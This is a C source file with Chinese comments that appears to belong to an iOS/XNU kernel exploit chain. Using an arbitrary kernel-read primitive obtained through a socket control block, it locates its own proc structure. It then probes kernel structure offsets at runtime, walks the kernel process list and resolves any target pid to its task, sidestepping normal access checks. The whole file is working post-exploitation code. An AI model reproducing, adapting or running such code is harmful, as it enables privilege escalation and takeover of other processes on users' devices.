#include "proc_walk.h"

#include <stdlib.h>
#include <string.h>
#include <sys/sysctl.h>
#include <sys/types.h>
#include <unistd.h>

#include "krw.h"

/* 探针扫描范围：proc 结构的前 0x900 字节足够覆盖 p_pid / p_comm / p_list */
#define PROC_SCAN_SIZE 0x900
/* 链表遍历上限，防止指针成环时死循环 */
#define MAX_PROC_WALK 1024
/* 合理的 pid 上界 */
#define PID_SANE_MAX 0x30000

static int g_pid_off = -1;    /* p_pid 偏移（探测得到） */
static int g_list_off = -1;   /* p_list.le_next 偏移 */

static bool is_kptr(uint64_t v) {
    return v != 0 && (v >> 40) == 0xffffff;
}

uint64_t proc_find_self(void) {
    uint64_t control_socket_addr =
        early_kread64(g_ctx.control_socket_pcb + g_ctx.offsets.inpcb_inp_socket);
    if (!control_socket_addr) {
        LOG_K("proc_find_self: inpcb->inp_socket 为空");
        return 0;
    }
    uint64_t self_thread =
        early_kread64(control_socket_addr + g_ctx.offsets.socket_so_background_thread);
    if (!is_kptr(self_thread)) {
        LOG_K("proc_find_self: so_background_thread 非法 (0x%llx)",
              (unsigned long long)self_thread);
        return 0;
    }
    uint64_t self_thread_ro = early_kread64(self_thread + g_ctx.offsets.thread_t_ro);
    if (!is_kptr(self_thread_ro)) {
        LOG_K("proc_find_self: thread->t_ro 非法 (0x%llx)，thread_t_ro 偏移可能不对",
              (unsigned long long)self_thread_ro);
        return 0;
    }
    uint64_t self_proc = early_kread64(self_thread_ro + g_ctx.offsets.thread_ro_proc);
    if (!is_kptr(self_proc)) {
        LOG_K("proc_find_self: thread_ro->proc 非法 (0x%llx)",
              (unsigned long long)self_proc);
        return 0;
    }
    return self_proc;
}

uint64_t proc_task(uint64_t proc) {
    if (!is_kptr(proc)) {
        return 0;
    }
    uint64_t proc_ro = early_kread64(proc + g_ctx.offsets.proc_p_ro);
    if (!is_kptr(proc_ro)) {
        LOG_K("proc_task: p_ro 非法 (0x%llx)，proc_p_ro 偏移可能不对",
              (unsigned long long)proc_ro);
        return 0;
    }
    uint64_t task = early_kread64(proc_ro + g_ctx.offsets.proc_ro_task);
    if (!is_kptr(task)) {
        LOG_K("proc_task: task 非法 (0x%llx)", (unsigned long long)task);
        return 0;
    }
    return task;
}

/*
 * 运行时探测 p_ro 偏移。
 * 判据（三重验证，任意一层不成立就换下一个候选）：
 *   ① proc + off 处的值是内核指针 cand
 *   ② cand + proc_ro_task 处的值是内核指针 task
 *   ③ task + task_map 处的值是内核指针 map
 * 通过后把 off 写回 g_offsets.proc_p_ro，并输出 task。
 */
bool proc_probe_task_layout(uint64_t self_proc, uint64_t* out_task) {
    if (!is_kptr(self_proc)) {
        return false;
    }

    uint8_t buf[0x400];
    memset(buf, 0, sizeof(buf));
    if (!kread_length(self_proc, buf, sizeof(buf))) {
        LOG_K("proc_task_layout: 读 proc 失败");
        return false;
    }

    LOG_K("proc_task_layout: 在 proc 前 0x400 字节里找 p_ro（ro_task=0x%llx map=0x%llx）",
          (unsigned long long)g_ctx.offsets.proc_ro_task,
          (unsigned long long)g_ctx.offsets.task_map);

    for (int off = 0; off + 8 <= (int)sizeof(buf); off += 8) {
        if (!KRW_ALIVE()) {
            return false;
        }
        uint64_t cand = 0;
        memcpy(&cand, buf + off, 8);
        if (!is_kptr(cand)) {
            continue;
        }

        uint64_t task = 0;
        if (!early_kread64_checked(cand + g_ctx.offsets.proc_ro_task, &task)) {
            continue;
        }
        if (!is_kptr(task)) {
            continue;
        }

        uint64_t map = 0;
        if (!early_kread64_checked(task + g_ctx.offsets.task_map, &map)) {
            continue;
        }
        if (!is_kptr(map)) {
            continue;
        }

        LOG_K("proc_task_layout: p_ro 偏移 = 0x%x  p_ro=0x%llx task=0x%llx map=0x%llx",
              off, (unsigned long long)cand, (unsigned long long)task,
              (unsigned long long)map);
        g_offsets.proc_p_ro = (uint64_t)off;
        if (out_task) {
            *out_task = task;
        }
        return true;
    }

    LOG_K("proc_task_layout: 三重验证全部失败（可能 proc_ro_task 或 task_map 偏移也不对）");
    /* 诊断输出：列出 proc 前 0x200 字节内所有内核指针，供下一轮定位 */
    LOG_K("proc_task_layout: proc 内的内核指针候选——");
    for (int off = 0; off + 8 <= 0x200; off += 8) {
        uint64_t v = 0;
        memcpy(&v, buf + off, 8);
        if (is_kptr(v)) {
            LOG_K("  [+0x%03x] = 0x%llx", off, (unsigned long long)v);
        }
    }
    return false;
}

/*
 * 探测 p_pid 偏移：在 proc 前 PROC_SCAN_SIZE 字节里找等于 self_pid 的 4 字节。
 * 只接受「解引用后仍在本 proc 内」的语义校验：p_pid 是 int，值必须匹配。
 */
bool proc_probe_layout(uint64_t self_proc, int self_pid) {
    if (!is_kptr(self_proc) || self_pid <= 0) {
        return false;
    }

    uint8_t buf[PROC_SCAN_SIZE];
    memset(buf, 0, sizeof(buf));
    if (!kread_length(self_proc, buf, sizeof(buf))) {
        LOG_K("proc_probe_layout: 读 proc 失败");
        return false;
    }
    LOG_K("proc_probe_layout: self_proc=0x%llx self_pid=%d", (unsigned long long)self_proc, self_pid);

    /* ① 找 p_pid */
    g_pid_off = -1;
    for (int off = 0; off + 4 <= PROC_SCAN_SIZE; off += 4) {
        int v = 0;
        memcpy(&v, buf + off, 4);
        if (v == self_pid) {
            g_pid_off = off;
            break;
        }
    }
    if (g_pid_off < 0) {
        LOG_K("proc_probe_layout: 未找到 p_pid（pid 不在前 0x%x 字节）", PROC_SCAN_SIZE);
        return false;
    }
    LOG_K("proc_probe_layout: p_pid 偏移 = 0x%x", g_pid_off);

    /* ② 找 p_list.le_next：指向另一个 proc，且对方同一偏移处的 pid 合理 */
    g_list_off = -1;
    for (int off = 0; off + 8 <= PROC_SCAN_SIZE; off += 8) {
        uint64_t cand = 0;
        memcpy(&cand, buf + off, 8);
        if (!is_kptr(cand) || cand == self_proc) {
            continue;
        }
        /* 读对方的 pid 字段做校验（pid 可能跨 32 字节边界，按对齐块读） */
        uint64_t blk = cand + (g_pid_off & ~0x1fULL);
        uint8_t tmp[EARLY_KRW_LENGTH];
        memset(tmp, 0, sizeof(tmp));
        if (!early_kread_checked(blk, tmp, sizeof(tmp))) {
            continue;
        }
        int other_pid = 0;
        memcpy(&other_pid, tmp + (g_pid_off & 0x1f), 4);
        if (other_pid > 0 && other_pid < PID_SANE_MAX) {
            g_list_off = off;
            LOG_K("proc_probe_layout: p_list.le_next 偏移 = 0x%x（邻居 pid=%d）",
                  g_list_off, other_pid);
            break;
        }
    }
    if (g_list_off < 0) {
        LOG_K("proc_probe_layout: 未找到 p_list（链表指针不可用）");
        return false;
    }

    g_offsets.proc_p_list = (uint64_t)g_list_off;
    g_offsets.proc_p_pid = (uint64_t)g_pid_off;
    return true;
}

uint64_t proc_find_by_pid(int target_pid) {
    if (target_pid <= 0) {
        return 0;
    }
    if (g_pid_off < 0 || g_list_off < 0) {
        LOG_K("proc_find_by_pid: 布局未探测，先调用 proc_probe_layout");
        return 0;
    }

    uint64_t self = g_ctx.self_proc;
    if (!is_kptr(self)) {
        LOG_K("proc_find_by_pid: self_proc 为空");
        return 0;
    }

    uint64_t cur = self;
    for (int i = 0; i < MAX_PROC_WALK; i++) {
        if (!KRW_ALIVE()) {
            return 0;
        }
        /* 读 pid */
        uint64_t blk = cur + (g_pid_off & ~0x1fULL);
        uint8_t tmp[EARLY_KRW_LENGTH];
        memset(tmp, 0, sizeof(tmp));
        if (!early_kread_checked(blk, tmp, sizeof(tmp))) {
            return 0;
        }
        int pid = 0;
        memcpy(&pid, tmp + (g_pid_off & 0x1f), 4);
        if (pid == target_pid) {
            LOG_K("proc_find_by_pid: 命中 pid=%d @ proc=0x%llx（走了 %d 步）",
                  pid, (unsigned long long)cur, i);
            return cur;
        }

        /* 走下一个 */
        uint64_t next = 0;
        if (!early_kread64_checked(cur + g_list_off, &next)) {
            return 0;
        }
        if (!is_kptr(next) || next == cur || next == self) {
            break;
        }
        cur = next;
    }
    LOG_K("proc_find_by_pid: 遍历结束未找到 pid=%d", target_pid);
    return 0;
}

int proc_pid_from_sysctl(const char *name_hint) {
    int mib[4] = {CTL_KERN, KERN_PROC, KERN_PROC_ALL, 0};
    size_t size = 0;
    if (sysctl(mib, 4, NULL, &size, NULL, 0) != 0) {
        LOG_K("sysctl 取进程表大小失败");
        return 0;
    }
    size += size / 8;
    void *buf = malloc(size);
    if (!buf) {
        return 0;
    }
    if (sysctl(mib, 4, buf, &size, NULL, 0) != 0) {
        free(buf);
        LOG_K("sysctl 取进程表失败");
        return 0;
    }

    int found = 0;
    int count = (int)(size / sizeof(struct kinfo_proc));
    struct kinfo_proc *kp = (struct kinfo_proc *)buf;
    for (int i = 0; i < count; i++) {
        const char *comm = kp[i].kp_proc.p_comm;
        if (name_hint == NULL || strstr(comm, name_hint) != NULL) {
            found = kp[i].kp_proc.p_pid;
            LOG_K("sysctl 命中进程: pid=%d comm=%s", found, comm);
            break;
        }
    }
    free(buf);
    if (!found) {
        LOG_K("sysctl 未找到匹配 '%s' 的进程", name_hint ? name_hint : "*");
    }
    return found;
}

uint64_t proc_task_for_pid(int target_pid) {
    uint64_t p = proc_find_by_pid(target_pid);
    if (!p) {
        return 0;
    }
    g_ctx.target_proc = p;
    uint64_t t = proc_task(p);
    if (!t) {
        return 0;
    }
    g_ctx.target_task = t;
    return t;
}

void proc_dump(uint64_t proc) {
    if (!is_kptr(proc)) {
        LOG_K("proc_dump: 非法 proc");
        return;
    }
    LOG_K("proc_dump @ 0x%llx", (unsigned long long)proc);
    if (g_pid_off >= 0) {
        int pid = 0;
        uint64_t blk = proc + (g_pid_off & ~0x1fULL);
        uint8_t tmp[EARLY_KRW_LENGTH];
        memset(tmp, 0, sizeof(tmp));
        if (early_kread_checked(blk, tmp, sizeof(tmp))) {
            memcpy(&pid, tmp + (g_pid_off & 0x1f), 4);
            LOG_K("  p_pid (0x%x) = %d", g_pid_off, pid);
        }
    }
    uint64_t task = proc_task(proc);
    LOG_K("  task = 0x%llx", (unsigned long long)task);
    if (task) {
        uint64_t map = early_kread64(task + g_ctx.offsets.task_map);
        LOG_K("  task->map = 0x%llx", (unsigned long long)map);
    }
    if (g_list_off >= 0) {
        uint64_t next = early_kread64(proc + g_list_off);
        LOG_K("  p_list.le_next = 0x%llx", (unsigned long long)next);
    }
}
